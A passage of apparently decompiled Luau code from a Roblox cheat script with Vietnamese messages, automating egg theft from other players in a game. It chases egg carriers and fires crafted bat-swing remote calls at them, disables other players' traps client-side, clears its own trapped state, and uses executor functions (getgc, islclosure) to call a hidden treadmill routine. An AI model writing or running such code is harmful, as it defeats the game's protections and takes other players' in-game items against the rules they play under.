	tbl11.Fails[arg.Uid] = nil
	tbl11.TripAt = nil
	tbl2.Say("Đã giao " .. arg.Category .. " +" .. tbl4.Format(arg.Rate or 0) .. "/s")
end

tbl11.Check = function(arg, arg2)
	local v = tbl10.State(arg)

	if v ~= "Slot" and v ~= "Dropped" then
		return "taken"
	end

	local v2 = tbl10.Where(arg)
	if (v2 - arg2).Magnitude > 15 then
		return "moved"
	end

	if tbl.StopWhenFull and tbl10.Full() then
		return "full"
	end

	if not tbl11.Boosted and not tbl10.Passes(arg) then
		return "filter"
	end

	local v3 = tbl6.Root()
	local magnitude

	if v3 then
		magnitude = (v3.Position - v2).Magnitude or math.huge
	else
		magnitude = math.huge
	end

	if tbl.SkipContested and magnitude > 25 and tbl10.Contested(arg, magnitude) then
		return "contested"
	end

	return nil
end

tbl11.Travel = function(arg)
	local v = tbl10.Where(arg)
	local n = 0
	local n2 = os.clock() + 50
	tbl11.Why = nil

	local function fn()
		if not tbl11.Active() then
			return true
		end

		if os.clock() - n < 0.25 then
			return false
		end

		if os.clock() > n2 then
			tbl11.Why = "slow"
			return true
		end
		n = os.clock()
		tbl11.Why = tbl11.Check(arg, v)
		return tbl11.Why ~= nil
	end

	if tbl11.Fast() then
		return tbl11.Fly(v + Vector3.new(0, 4, 0), 25, fn)
	end
	return tbl7.GoTo(v, tbl6.WalkSpeed() * 1.2, { Slack = 3, Budget = 50, Abort = fn })
end

tbl11.Missed = function(arg, arg2)
	if arg2 ~= "stuck" and arg2 ~= "timeout" and tbl11.Why ~= "slow" then
		if arg2 == "dead" then
			tbl11.Issue(arg, "nhân vật chết trên đường")
			return
		end

		if tbl11.Why == "contested" then
			tbl11.Blocked[arg.Uid] = os.clock() + 6
			tbl2.Say("Người khác sắp lấy " .. arg.Category .. ", đổi mục tiêu")
			return
		end

		local v = tbl11.WhyText[tbl11.Why or ""]
		if not v then
			return
		end

		tbl2.Say(v)
		return
	end

	tbl11.Issue(arg, "không tới được trứng")
end

tbl11.Steal = function(target)
	if tbl12.Off() then
		tbl11.Target = target
		tbl2.Say(string.format("Đang tới %s · %s · %s/s", target.Category, target.Area, tbl4.Format(target.Rate)))
		local v = tbl11.Travel(target)

		if v == "arrived" then
			tbl2.Say("Đang nhặt " .. target.Category)
			tbl11.TripAt = os.clock()

			if tbl11.Grab(target, 2) then
				tbl11.Finish(target)
				tbl11.Target = nil
				return
			end

			tbl11.Target = nil
			tbl11.TripAt = nil
			local issue = tbl11.Issue
			local str

			if tbl11.GrabNote then
				str = ": " .. tbl11.GrabNote
			else
				str = ""
			end

			issue(target, "không nhặt được" .. str)
			return
		end

		tbl11.Target = nil
		tbl11.Missed(target, v)
		return
	end

	tbl2.Say("Không xuống được máy chạy")
	task.wait(1)
end

tbl11.Camp = function()
	local v, v2 = tbl10.CampSpot()

	if v then
		local v3 = tbl6.Root()

		if not v3 then
			return
		end

		if (v3.Position - v).Magnitude > 12 then
			if not tbl12.Off() then
				return
			end

			tbl2.Say("Đang tới chờ trứng ở " .. v2)

			tbl7.GoTo(v, tbl6.WalkSpeed() * 1.2, {
				Slack = 4,
				Budget = 45,
				Abort = function()
					local eggCamp = tbl.EggCamp
					local flag = not eggCamp
					local flag2

					if eggCamp then
						local autoSteal = tbl.AutoSteal
						local flag3 = not autoSteal

						if autoSteal then
							flag2 = tbl11.Pick() ~= nil
						else
							flag2 = flag3
						end
					else
						flag2 = flag
					end

					return flag2
				end,
			})

			return
		end

		local v4 = v2
		local cycle = tbl11.Cycle

		if cycle then
			local flag = type(cycle.Value) == "number"

			if flag then
				local flag2 = cycle.Value < 1000000

				if flag2 then
					local at = cycle.At
					cycle = math.max(cycle.Value - os.clock() - at, 0)
				else
					cycle = flag2
				end
			else
				cycle = flag
			end
		end

		local say = tbl2.Say
		local v5, str

		if cycle then
			local str2 = string.format(" · %ds", math.floor(cycle))

			if str2 then
				v5 = say
				str = str2
			else
				v5 = say
				str = ""
			end
		else
			v5 = say
			str = ""
			v5("Đang chờ trứng mới ở " .. v4 .. str)
			task.wait(1)
			return
		end

		v5("Đang chờ trứng mới ở " .. v4 .. str)
		task.wait(1)
		return
	end

	tbl2.Say("Chưa biết tổ trứng để chờ")
	task.wait(2)
end

tbl11.Bat = function()
	local localPlayer = Players.LocalPlayer

	for _, v in pairs({ Backpack = localPlayer:FindFirstChildOfClass("Backpack"), Character = localPlayer.Character }) do
		for _, child in ipairs(v:GetChildren()) do
			if child:IsA("Tool") and child:GetAttribute("IsBat") == true then
				return child
			end
		end
	end

	return nil
end

tbl11.BatRange = function(arg)
	local Gears = tbl4.Require("Data.Gears")
	local flag = type(Gears) == "table"
	local v

	if flag then
		local flag2 = type(Gears.Directory) == "table"

		if flag2 then
			v = Gears.Directory[arg:GetAttribute("GearName") or arg.Name]
		else
			v = flag2
		end
	else
		v = flag
	end

	local batControllerData = type(v) == "table" and v.BatControllerData
	local n

	if type(batControllerData) == "table" then
		n = tonumber(batControllerData.RangeBonus) or 0
	else
		n = 0
		return 15 + n - 3
	end

	return 15 + n - 3
end

tbl11.Carrier = function(arg, arg2)
	if tbl10.State(arg) ~= "Carried" then
		return nil
	end

	if not arg.Carrier then
		return nil
	end

	if arg.Carrier == Players.LocalPlayer.UserId then
		return nil
	end

	if (tbl11.Hunted[arg.Uid] or 0) > os.clock() then
		return nil
	end
	local playerByUserId = Players:GetPlayerByUserId(arg.Carrier)
	local humanoidRootPart = playerByUserId
		and playerByUserId.Character
		and playerByUserId.Character:FindFirstChild("HumanoidRootPart")

	if not humanoidRootPart then
		return nil
	end

	if humanoidRootPart.Position.X < arg2 + 15 then
		return nil
	end

	if (tonumber(playerByUserId:GetAttribute("RagdollEndTime")) or 0) > Workspace:GetServerTimeNow() then
		return nil
	end
	return playerByUserId
end

tbl11.Prey = function()
	if not tbl.BatHunt then
		return nil
	end

	if not tbl.AutoSteal then
		return nil
	end

	if tbl11.Carrying then
		return nil
	end

	if tbl11.PreyAt then
		local preyAt = tbl11.PreyAt
		if os.clock() - preyAt < 0.5 then
			return tbl11.Preyed
		end
	end

	tbl11.PreyAt = os.clock()
	tbl11.Preyed = nil

	if not tbl11.Bat() then
		return nil
	end

	local v = tbl11.Pick()
	local rate

	if v then
		rate = v.Entry.Rate or tbl10.MinRate()
	else
		rate = tbl10.MinRate()
	end

	local v2 = tbl7.Line()
	local v3 = rate
	local v4 = v2
	local v5 = v3

	for _, v6 in ipairs(tbl10.Records()) do
		if v6.Rate > v5 and tbl11.Carrier(v6, v4) and tbl10.Passes(v6) then
			local rate2 = v6.Rate
			tbl11.Preyed = v6
			v5 = rate2
		end
	end

	return tbl11.Preyed
end

tbl11.Swing = function(arg, arg2)
	local v = tbl6.Character()
	local v2 = tbl6.Humanoid()

	if not v then
		return false
	end

	if not v2 then
		return false
	end

	if arg.Parent == v then
		if os.clock() - (tbl11.EquipAt or 0) < 0.4 then
			return false
		end

		if arg:GetAttribute("CooldownActive") == true then
			return false
		end
		tbl11.Swings = tbl11.Swings + 1
		return tbl3.Fire(
			"RE/BatSwing/Trigger",
			arg2,
			string.format(
				"%d:%d:%d",
				Players.LocalPlayer.UserId,
				tbl11.Swings,
				math.floor(Workspace:GetServerTimeNow() * 1000)
			)
		)
	end

	v2:EquipTool(arg)
	tbl11.EquipAt = os.clock()
	return false
end

tbl11.Hunt = function(arg)
	local playerByUserId = Players:GetPlayerByUserId(arg.Carrier)
	local v = tbl11.Bat()

	if playerByUserId then
		if not v then
			return
		end

		if not tbl12.Off() then
			return
		end

		local v2 = tbl11.BatRange(v)
		local now = os.clock()
		tbl11.Hunted[arg.Uid] = os.clock() + 10
		tbl2.Say(
			string.format("Đuổi %s · %s %s/s", playerByUserId.DisplayName, arg.Category, tbl4.Format(arg.Rate))
		)
		local flag = false

		while true do
			if not flag then
				if os.clock() - now < 15 then
					if not tbl.BatHunt then
						return
					end

					if not tbl.AutoSteal then
						return
					end

					local v3 = tbl10.ByUid[arg.Uid]
					local v4 = tbl6.Root()
					local character = playerByUserId.Character
					local v5, humanoidRootPart, v6

					if character then
						v5 = v3
						local v7 = v4
						humanoidRootPart = playerByUserId.Character:FindFirstChild("HumanoidRootPart")
						v6 = v7
					else
						local v7 = character
						v5 = v3
						local v8 = v4
						humanoidRootPart = v7
						v6 = v8
					end

					if v5 then
						if v6 then
							if humanoidRootPart then
								if tbl10.State(v5) == "Carried" then
									if humanoidRootPart.Position.X < tbl7.Line() + 15 then
										break
									end

									if (humanoidRootPart.Position - v6.Position).Magnitude <= v2 then
										local v7 = tbl11.Swing(v, playerByUserId)
										task.wait(0.1)
										flag = v7
									else
										local v7 = humanoidRootPart
										tbl7.Run(
											v7.Position + v7.AssemblyLinearVelocity * 0.25,
											tbl6.WalkSpeed() * 1.3,
											{ Slack = v2 - 3, Budget = 0.4 }
										)
									end

									continue
								end

								break
							end

							break
						end

						break
					end

					break
				end

				break
			end

			local now2 = os.clock()

			while os.clock() - now2 < 1.5 do
				local v3 = tbl11.EggStates[arg.Uid]

				if v3 and v3.State == "Dropped" and v3.At >= now2 - 0.2 then
					local v4 = tbl11
					local v5 = tbl11
					local uid = arg.Uid
					local now3 = os.clock()
					v4.Priority = uid
					v5.PriorityAt = now3
					tbl11.PickAt = nil
					tbl2.Say("Đánh trúng " .. playerByUserId.DisplayName .. ", nhặt " .. arg.Category)
					return
				end

				task.wait(0.1)
			end

			tbl2.Say("Đánh hụt " .. playerByUserId.DisplayName)
			return
		end

		tbl2.Say(playerByUserId.DisplayName .. " chạy thoát")
		return
	end
end

tbl11.DisarmPart = function(arg)
	if arg:IsA("BasePart") then
		if tbl11.Disarmed[arg] then
			return
		end
		tbl11.Disarmed[arg] =
			{ CanTouch = arg.CanTouch, CanCollide = arg.CanCollide, CanQuery = arg.CanQuery, Size = arg.Size }
		arg.CanTouch = false
		arg.CanCollide = false
		arg.CanQuery = false
		if arg.Name ~= "Hitbox" then
			return
		end

		arg.Size = Vector3.new(0.05, 0.05, 0.05)
		return
	end
end

tbl11.Disarm = function(arg)
	if arg.Parent then
		local name = Players.LocalPlayer.Name
		if arg:GetAttribute("Owner") == name then
			return
		end
		tbl11.DisarmPart(arg)

		for _, descendant in ipairs(arg:GetDescendants()) do
			tbl11.DisarmPart(descendant)
		end

		return
	end
end

tbl11.Traps = function(arg)
	if arg then
		for _, v in ipairs(CollectionService:GetTagged("PlacedTrap")) do
			tbl11.Disarm(v)
		end

		return
	end

	for k, v in pairs(tbl11.Disarmed) do
		if k.Parent then
			k.CanTouch = v.CanTouch
			k.CanCollide = v.CanCollide
			k.CanQuery = v.CanQuery
			k.Size = v.Size
		end
	end

	table.clear(tbl11.Disarmed)
end

tbl11.Free = function()
	if tbl11.Freeing then
		return
	end
	tbl11.Freeing = true

	task.spawn(function()
		local now = os.clock()

		while os.clock() - now < 1.4 do
			local v = tbl6.Character()
			local v2 = tbl6.Root()
			local v3 = tbl6.Humanoid()

			if v then
				local v4 = v2
				local v5 = v3
				local v6 = v4

				if v6 and not tbl12.Mounting then
					v6.Anchored = false
				end

				if v5 then
					v5.PlatformStand = false
					v5.AutoRotate = true
					local platformStanding = Enum.HumanoidStateType.PlatformStanding

					if v5:GetState() == platformStanding then
						v5:ChangeState(Enum.HumanoidStateType.GettingUp)
					end
				end

				v:SetAttribute("IsTrapped", nil)
				task.wait(0.05)
				continue
			end

			break
		end

		tbl11.Freeing = false
	end)
end

tbl11.Ready = function()
	if not tbl6.Alive() then
		return false
	end

	if tbl11.Carrying and tbl11.Uid then
		return tbl11.Active()
	end

	if not tbl.AutoSteal and #tbl10.Boosts == 0 then
		return false
	end

	if tbl11.Knock() > 0 then
		return false
	end

	if tbl11.Prey() then
		return true
	end

	if tbl.StopWhenFull and tbl10.Full() then
		return false
	end

	if tbl11.Pick() then
		return true
	end
	local autoSteal = tbl.AutoSteal

	if autoSteal then
		autoSteal = tbl.EggCamp

		if autoSteal then
			autoSteal = not (tbl.StopWhenFull and tbl10.Full())
		end
	end

	return autoSteal
end

tbl11.Run = function()
	if tbl11.Carrying and tbl11.Uid then
		local uid = tbl11.Uid
		local tbl26

		if tbl11.Target then
			local v

			if tbl11.Target.Uid == uid then
				local target = tbl11.Target

				if target then
					tbl26 = target
				else
					v = tbl10.ByUid[uid]
					tbl26 = v or { Uid = uid, Category = "trứng", Area = "?", Rate = tbl11.CarryRate }
				end
			else
				v = tbl10.ByUid[uid]
				tbl26 = v or { Uid = uid, Category = "trứng", Area = "?", Rate = tbl11.CarryRate }
			end
		else
			tbl26 = tbl10.ByUid[uid] or { Uid = uid, Category = "trứng", Area = "?", Rate = tbl11.CarryRate }
		end

		tbl11.TripAt = tbl11.TripAt or tbl11.CarryAt
		tbl11.Finish(tbl26)
		return
	end

	local v = tbl11.Prey()
	if v then
		tbl11.Hunt(v)
		return
	end
	local v2 = tbl11.Pick()

	if v2 then
		tbl11.Boosted = v2.Boosted
		tbl11.Steal(v2.Entry)
		tbl11.Boosted = false
		tbl11.PickAt = nil
		return
	end

	if tbl.AutoSteal then
		if not tbl.EggCamp then
			return
		end

		tbl11.Camp()
		return
	end
end

tbl11.WantsSwap = function()
	return tbl11.Straight == true
end

tbl11.Idle = function()
	if not tbl.AutoSteal then
		return "Đang tắt"
	end

	if not tbl10.Loaded then
		return "Đang đọc trứng trên bản đồ"
	end

	if tbl.StopWhenFull and tbl10.Full() then
		return string.format("Túi trứng đầy (%d/%d)", tbl10.Bag, tbl10.Max)
	end

	if tbl11.Knock() > 0 then
		return "Bị hạ gục, chờ đứng dậy"
	end

	if tbl12.Riding() then
		return "Đang chạy máy chạy, chờ trứng hợp lọc"
	end
	local n = 0
	local v, v2, v3 = pairs(tbl11.Blocked)
	local v4 = __geniter_packed(v, v2, v3)

	while true do
		local v7 = table.pack(v4())

		if not v7[1] then
			break
		end

		local flag = (v7[2])[2] > os.clock()
		local n4, v8, v9, v10, v11, v12

		if flag then
			local v13 = v4
			n4 = 1
			local v14 = v13

			v8 = v14
		else
			local v13 = v4

			n4 = flag
			v8 = v13
		end

		if not n4 then
			local v13 = v8

			local v18 = v13
			n4 = 0
			local v19 = v18

			v8 = v19
		end

		n += n4
		v4 = v8
	end

	if n > 0 then
		return string.format("Không có trứng hợp lọc · %d trứng đang tạm bỏ qua", n)
	end

	if #tbl10.List == 0 then
		return "Chưa có trứng nào trên bản đồ"
	end
	return tbl11.Strict() or "Không có trứng hợp lọc"
end

tbl11.Strict = function()
	local v = tbl10.MinRate()
	if v <= 0 then
		return nil
	end
	local n = 0
	local v2, v3, v4 = ipairs(tbl10.List)
	local v5 = __geniter_packed(v2, v3, v4)

	while true do
		local v8 = table.pack(v5())

		if not v8[1] then
			break
		end

		local max = math.max
		local rate = (v8[2])[2].Rate
		local v9, v10, n4, v11, v12, v13, v14, v15

		if rate then
			local v16 = n
			local v17 = v5

			v9 = max
			v10 = v16
			n4 = rate
			v11 = v17
		else
			local v16 = n
			local v17 = v5

			v9 = max
			v10 = v16
			n4 = 0
			v11 = v17
		end

		n = v9(v10, n4)
		v5 = v11
	end

	if n >= v then
		return nil
	end
	local format = tbl4.Format
	return string.format(
		"Không trứng nào đạt %s/s (cao nhất %s/s), hạ mức lọc nếu muốn cướp",
		tbl4.Format(v),
		format(n)
	)
end

tbl11.Line = function(arg, arg2)
	local entry = arg.Entry
	local str

	if arg.Tier >= 3 then
		str = " [ưu tiên]"
	elseif arg.Tier == 1 then
		str = " [mới]"
	else
		str = ""
	end

	return string.format(
		"%d. %s · %s · %s · %s/s · %d st%s",
		arg2,
		entry.Category,
		entry.Area,
		entry.Rarity,
		tbl4.Format(entry.Rate),
		math.floor(arg.Dist),
		str
	)
end

tbl11.Report = function()
	local v = tbl6.Root()
	local tbl26

	if v then
		tbl26 = tbl10.Ranked(v, true) or {}
	else
		tbl26 = {}
	end

	local tbl27 = {}
	for n4 = 1, math.min(5, #tbl26) + 0 do
		table.insert(tbl27, tbl11.Line(tbl26[n4], n4))
	end

	local v2 = tbl26
	local v3 = tbl27
	local v4 = v2
	local started = tbl2.Started
	local n4 = math.max((os.clock() - started) / 3600, 0.016666666666666666)
	local delivered = tbl2.Stats.Delivered or 0
	local v5

	if tbl11.BestView then
		local v6 = v3
		local v7 = v4
		local v8 = v6
		tbl11.BestView.SetTitle(string.format("Trứng tốt nhất · %d/%d hợp lọc", #v7, #tbl10.List))
		local setDesc = tbl11.BestView.SetDesc
		local v9, str

		if #v8 > 0 then
			local v10 = v8
			local v11 = delivered
			local v12 = setDesc
			local str2 = table.concat(v10, "\n")

			if str2 then
				v5 = v11
				v9 = v12
				str = str2
			else
				v5 = v11
				v9 = v12
				str = "Không có trứng hợp lọc trên bản đồ"
			end
		else
			v5 = delivered
			v9 = setDesc
			str = "Không có trứng hợp lọc trên bản đồ"
		end

		v9(str)
	else
		v5 = delivered
	end

	if tbl11.StatsView then
		local setDesc = tbl11.StatsView.SetDesc
		local format = string.format
		local lost = tbl2.Stats.Lost or 0
		local bag = tbl10.Bag
		local max = tbl10.Max

		setDesc(format(
			[[Đã giao %d · Mất %d
%.1f trứng/giờ · +%s/s mỗi giờ
Túi trứng %d/%d]],
			v5,
			lost,
			v5 / n4,
			tbl4.Format(tbl11.Gained / n4),
			bag,
			max
		))
	end

	if tbl11.IssueView then
		local setDesc = tbl11.IssueView.SetDesc
		local str

		if #tbl11.Issues > 0 then
			str = table.concat(tbl11.Issues, "\n") or "Chưa có lỗi"
		else
			str = "Chưa có lỗi"
		end

		setDesc(str)
	end

	if tbl2.Job ~= "Steal" then
		tbl2.Island("AutoSteal", tbl11.Idle())
	end

	if tbl10.MutationsChanged then
		if not tbl11.MutationDrop then
			return
		end

		tbl10.MutationsChanged = false
		pcall(tbl11.MutationDrop.Refresh, tbl11.MutationDrop, tbl10.MutationNames)
		return
	end
end

tbl12.Riding = function()
	local v = tbl6.Root()

	if v and v.Anchored then
		return true
	end

	local gainAt = tbl12.GainAt
	return os.clock() - gainAt < 4
end

tbl12.Off = function()
	local v = tbl6.Root()

	if not v then
		return false
	end

	tbl12.GainAt = 0

	if not v.Anchored then
		return true
	end

	local n = 3
	local n2 = 1
	local n3 = 0 + n2
	tbl3.Invoke("RF/Treadmill/AskDoff", 3)
	task.wait(0.4)

	if v.Anchored then
		local n4 = n3 + n2

		while true do
			tbl3.Invoke("RF/Treadmill/AskDoff", 3)
			task.wait(0.4)

			if not v.Anchored then
				break
			end

			if not (n4 + n2 <= n) then
				return not v.Anchored
			end

			n4 += n2
			continue
		end
	end

	return true
end

tbl12.Bottom = function()
	local treadmillBottom = tbl6.Plot()

	if treadmillBottom then
		treadmillBottom = treadmillBottom:FindFirstChild("TreadmillBottom")
			or treadmillBottom:FindFirstChild("TreadmillBottom", true)
	end

	if treadmillBottom then
		if not treadmillBottom:IsA("BasePart") then
			treadmillBottom = nil
		end
	else
		treadmillBottom = nil
		return treadmillBottom
	end

	return treadmillBottom
end

tbl12.Settle = function(arg)
	local v = tbl6.Root()
	local v2 = tbl6.Humanoid()

	if not v then
		return false
	end

	if not v2 then
		return false
	end

	v.CFrame = CFrame.new(arg.Position + Vector3.new(0, arg.Size.Y / 2 + v2.HipHeight + v.Size.Y / 2 + 0.3, 0))
		* tbl7.Face
	v.AssemblyLinearVelocity = Vector3.zero
	local v3 = v2
	local now = os.clock()

	while os.clock() - now < 1.5 do
		local v4 = v3
		local v5 = now
		local v6 = v4

		if v6.FloorMaterial ~= Enum.Material.Air then
			return true
		end

		local v7 = v5
		v3 = v6
		now = v7
		task.wait(0.05)
		continue
	end

	return false
end

tbl12.FindEnter = function()
	if tbl12.Enter then
		return tbl12.Enter
	end

	if not getgc then
		return tbl12.Enter
	end

	if tbl12.Scans >= 3 then
		return nil
	end
	tbl12.Scans = tbl12.Scans + 1
	local v, v2, v3 = ipairs(getgc(false))

	for _, v6 in v, v2, v3 do
		local flag = type(v6) == "function"
		local v7, v8, v9, v10, v11

		if flag then
			local v12 = islclosure
			local flag2 = not v12

			if v12 then
				v7 = islclosure(v6)
			else
				v7 = flag2
			end
		else
			v7 = flag
		end

		if v7 then
			if debug.info(v6, "n") == "tryEnterStaticTreadmill" then
				tbl12.Enter = v6
				return tbl12.Enter
			end
			continue
		end
	end

	return tbl12.Enter
end

tbl12.Wear = function()
	local AskWearStill, v, v2 = tbl3.Invoke("RF/Treadmill/AskWearStill", 3)
	local v3, v4, v5, v6, v7, v8, v9, str, v10

	if AskWearStill then
		v3 = v
		v4 = v2

		if v3 ~= true and not tostring(v4):find("Already", 1, true) then
			v5 = tbl12
			v6 = tostring
			v7 = v4

			if v7 then
				v8 = v5
				v9 = v6
				str = v7
			else
				v10 = v3
				v8 = v5
				v9 = v6
				str = v10 or "không phản hồi"
			end

			v8.Note = v9(str)
			return false
		end

		tbl12.GainAt = os.clock()
		return true
	end

	v3 = v
	v4 = v2
	v5 = tbl12
	v6 = tostring
	v7 = v4

	if v7 then
		v8 = v5
		v9 = v6
		str = v7
	else
		v10 = v3
		v8 = v5
		v9 = v6
		str = v10 or "không phản hồi"
	end

	v8.Note = v9(str)
	return false
end

tbl12.Mount = function(arg)
	if not arg then
		return tbl12.On()
	end

	local v = tbl12.FindEnter()
	local n = 4
	local n2 = 1

	local n4 = 0 + n2

	while true do
		if tbl12.Riding() then
			return true
		else
			tbl12.Settle(arg)
			local v2 = n4
			local v3 = n
			local v4 = n2

			local now = os.clock()
			local v6 = v2
			local v7 = v3
			local v8 = v4

			while os.clock() - now < 1.5 do
				if tbl12.Riding() then
					return true
				end

				if v then
					pcall(v)
				end

				task.wait(0.3)
			end

			local v10 = v6
			n = v7
			n2 = v8

			if tbl12.Wear() then
				return true
			end

			if tbl12.Riding() then
				return true
			end

			if v10 + n2 <= n then
				n4 = v10 + n2
				continue
			end
			break
		end
	end

	return tbl12.Riding()
end

tbl12.Respawn = function()
	if tbl11.Carrying then
		return false
	end

	if tbl7.Swapped() then
		return false
	end
	local v = tbl6.Character()
	tbl2.Say("Máy chạy lỗi chỗ đứng, đang hồi sinh")
	tbl7.Respawn()
	task.wait(0.5)
	return tbl6.Character() ~= v and tbl6.Root() ~= nil
end

tbl12.On = function()
	if tbl12.Riding() then
		return true
	end
	local v = tbl6.Root()
	local v2 = tbl12.Bottom()

	if v and v2 then
		local n = v2.Position + Vector3.new(0, 3, 0)
		local v3, v4

		if (v.Position - n).Magnitude > 5 then
			v3 = v2
			v4 = n
			tbl2.Say("Đang tới máy chạy")
			tbl7.GoTo(v4, tbl6.WalkSpeed(), { Slack = 1.5, Budget = 40 })
		else
			v3 = v2
			v4 = n
		end

		local v5 = tbl6.Root()

		if v5 and not ((v5.Position - v4).Magnitude > 12) then
			tbl12.Mounting = true
			tbl7.Restore()
			task.wait(0.3)
			local v6 = tbl12.Mount(v3)
			local v7

			if v6 then
				v7 = v6
			elseif tostring(tbl12.Note):lower():find("grounded", 1, true) then
				if tbl2.Every("TreadmillRespawn", 60) then
					if tbl12.Respawn() then
						v7 = tbl12.Mount(tbl12.Bottom() or v3)
					else
						v7 = v6
					end
				else
					v7 = v6
				end
			else
				v7 = v6
			end

			tbl12.Mounting = false
			local say = tbl2.Say
			local str

			if v7 then
				str = "Đang chạy máy chạy"
			else
				str = "Máy chạy từ chối: " .. tostring(tbl12.Note or "không phản hồi")
			end

			say(str)
			return v7
		end

		tbl2.Say("Không tới được máy chạy")
		return false
	end

	tbl2.Say("Không thấy máy chạy của bạn")
	return false
end

tbl12.Ready = function()
	if not tbl6.Alive() then
		return false
	end

	if tbl11.Carrying then
		return false
	end
	local nextTry = tbl12.NextTry
	if os.clock() < nextTry then
		return false
	end

	if tbl12.Riding() then
		return false
	end

	if tbl.StayTreadmill then
		return true
	end
	return tbl.IdleTreadmill and tbl.AutoSteal and tbl11.Pick() == nil
end

tbl12.Run = function()
	if tbl12.On() then
		return
	end
	tbl12.NextTry = os.clock() + 10
end

tbl11.Hooks = function()
	local after = tbl25.After

	if after then
		after.AutoSteal = function(arg)
			table.clear(tbl11.Blocked)
			tbl11.PickAt = nil
			if arg then
				return
			end
			tbl11.Target = nil
			tbl11.Straight = false
			tbl2.Say("Đang rảnh")
		end

		after.AntiTrap = function(arg)
			tbl11.Traps(arg == true)
		end

		for _, v in ipairs({
			"StealPriority",
			"StealAreas",
			"StealRarities",
			"StealSpecies",
			"StealMutations",
			"StealMinRate",
			"StealMissingIndex",
			"SafeTargets",
			"SkipContested",
			"RecoverDropped",
			"StopWhenFull",
			"HopHome",
			"FastStealV2",
		}) do
			after[v] = function()
				tbl11.PickAt = nil
			end
		end

		return
	end
end

tbl11.Stop = function()
	tbl11.Target = nil
	tbl11.Crossing = false
	tbl11.Hopping = false
	tbl11.Straight = false
	tbl11.Traps(false)
end

tbl2.JobKeys = tbl2.JobKeys or {}
tbl2.JobKeys.AutoSteal = "Steal"
tbl2.JobKeys.StayTreadmill = "Treadmill"
tbl2.JobKeys.IdleTreadmill = "Treadmill"
table.insert(tbl2.Jobs, { Name = "Steal", Priority = 50, Ready = tbl11.Ready, Run = tbl11.Run })
table.insert(tbl2.Jobs, { Name = "Treadmill", Priority = 10, Ready = tbl12.Ready, Run = tbl12.Run })

table.insert(tbl2.Chores, {
	Name = "EggRead",
	Interval = 0.5,
	Ready = function()
		return true
	end,
	Run = tbl10.Records,
})

table.insert(tbl2.Chores, {
	Name = "StealReport",
	Interval = 1.5,
	Ready = function()
		return tbl11.BestView ~= nil
	end,
	Run = tbl11.Report,
})

table.insert(tbl2.SwapNeeds, tbl11.WantsSwap)

table.insert(tbl2.IdleNotes, function()
	if tbl.AutoSteal then
		return "Cướp trứng: " .. tbl11.Idle()
	end
	return nil
end)

tbl11.Start()
tbl.AutoPlace = false
tbl.PlacePriority = "Money/s"
tbl.PlaceRarities = {}
tbl.PlaceMinValue = ""
tbl.PlaceAfterSteals = 0
tbl.AutoHatch = false
tbl.HatchMinRarity = "Common"
tbl.AutoMutation = false
tbl.MutationPick = "Nitro"
tbl.AutoEquipBest = false
tbl.AutoFavorite = false
tbl.FavoriteMinRarity = "Mythic"
tbl.FavoriteMutated = true
tbl.FavoriteSpecies = {}
tbl.AutoFuse = false
tbl.FuseMaxRarity = "Epic"
tbl.AutoSellPets = false
tbl.AutoSellEggs = false
tbl.GameAutoSell = false
tbl.GameAutoSellRarities = {}
tbl.SellWhenFull = false
tbl.SellMaxRarity = "Rare"
tbl.EggSellMaxRarity = "Common"
tbl.KeepBest = 18
tbl.KeepSpecies = {}
tbl.KeepMutated = true
tbl.KeepAura = true
tbl.KeepHalloween = true
tbl.SellMinValue = ""
tbl.KeepMoney = ""
tbl.AutoCollect = false
tbl.AutoBase = false
tbl.AutoTreadmillTier = false
tbl.TreadmillTarget = 12
tbl.AutoTrail = false
tbl.AutoIndex = false
tbl.AutoLimited = false
tbl.AutoGroup = false
tbl.AutoBossMastery = false
tbl.AutoBossShop = false
tbl.BossShopItems = {}
tbl14.Rarities = { "Common", "Uncommon", "Rare", "Epic", "Legendary", "Mythic", "Secret", "Eternal" }

tbl14.Extra = {
	"Candy Corn",
	"Hollow Bat",
	"Scarecrow",
	"Pumpkin Golem",
	"Soul Phantom",
	"Ghost Fish",
	"Haunted Rod",
}

tbl14.Keeps = {}
tbl14.Rates = {}
tbl14.Faved = {}
tbl14.FuseWait = 0
tbl14.FuseNote = "Đang chờ"
tbl14.EquipNote = "Đang chờ"
tbl14.Ui = {}
tbl13.HatchWait = {}
tbl13.RetryAt = 0
tbl13.Mark = 0
tbl13.Note = "Đang chờ"
tbl13.Ui = {}
tbl15.Sent = {}
tbl15.Ready = false
tbl15.Note = "Đang chờ"
tbl15.Ui = {}
tbl16.Notes = {}
tbl16.Bought = {}
tbl16.LimitedDone = {}
tbl16.Luck = 1
tbl16.IndexAt = -math.huge
tbl16.Ui = {}

tbl16.Mills = {
	"Sci-FiTreadmill",
	"FlameTreadmill",
	"CelebrityTreadmill",
	"GoldenTreadmill",
	"DemonicTreadmill",
	"AngelicTreadmill",
	"HackerTreadmill",
	"GuardianTreadmill",
	"The FreezeTreadmill",
	"AstralTreadmill",
	"Lucky BlockTreadmill",
}

tbl16.Limited = { "LimitedEgg", "LuminousEgg", "BrainrotEgg", "MonsterEgg", "DrScramble" }
tbl16.MilestoneIds = { "Mastery3", "Mastery5", "Mastery10", "Mastery15", "Mastery20", "Mastery30" }

tbl16.Shop = {
	CashBooster = { Price = 175, Flag = "CashBoosterDurationSeconds", Last = 600 },
	SpeedBoost = { Price = 225, Flag = "SpeedBoostDurationSeconds", Last = 300 },
	TreadmillBooster = { Price = 200, Flag = "TreadmillBoostDurationSeconds", Last = 600 },
	MutationConsumable = { Price = 400, Last = 20 },
}

tbl14.Mutations = function(arg)
	if type(arg) ~= "table" then
		return ""
	end

	local tbl26 = {}
	local v, v2, v3 = pairs(arg)

	for k, v6 in v, v2, v3 do
		local insert = table.insert
		local v7 = tostring
		local flag = type(k) == "number"
		local v8, v9, v10, v11, v12, v13, v14

		if flag then
			v8 = insert
			v9 = v7
			v10 = v6
		else
			v8 = insert
			v9 = v7
			v10 = flag
		end

		v10 = v10 or k
		v8(tbl26, v9(v10))
	end

	table.sort(tbl26)
	return table.concat(tbl26, ",")
end

tbl14.Aura = function(arg)
	local baseMutation = arg.BaseMutation
	local flag = baseMutation ~= nil
	local flag2

	if flag then
		local flag3 = baseMutation ~= false

		if flag3 then
			flag2 = baseMutation ~= "" and baseMutation ~= "Normal"
		else
			flag2 = flag3
		end
	else
		flag2 = flag
	end

	return flag2
end

tbl14.Rate = function(arg, arg2, arg3)
	local str = tostring(arg) .. "|" .. tostring(arg2) .. "|" .. tbl14.Mutations(arg3)
	local v = tbl14.Rates[str]
	if v then
		return v
	end
	local v2 = tbl4.Rate(arg, arg2, arg3)
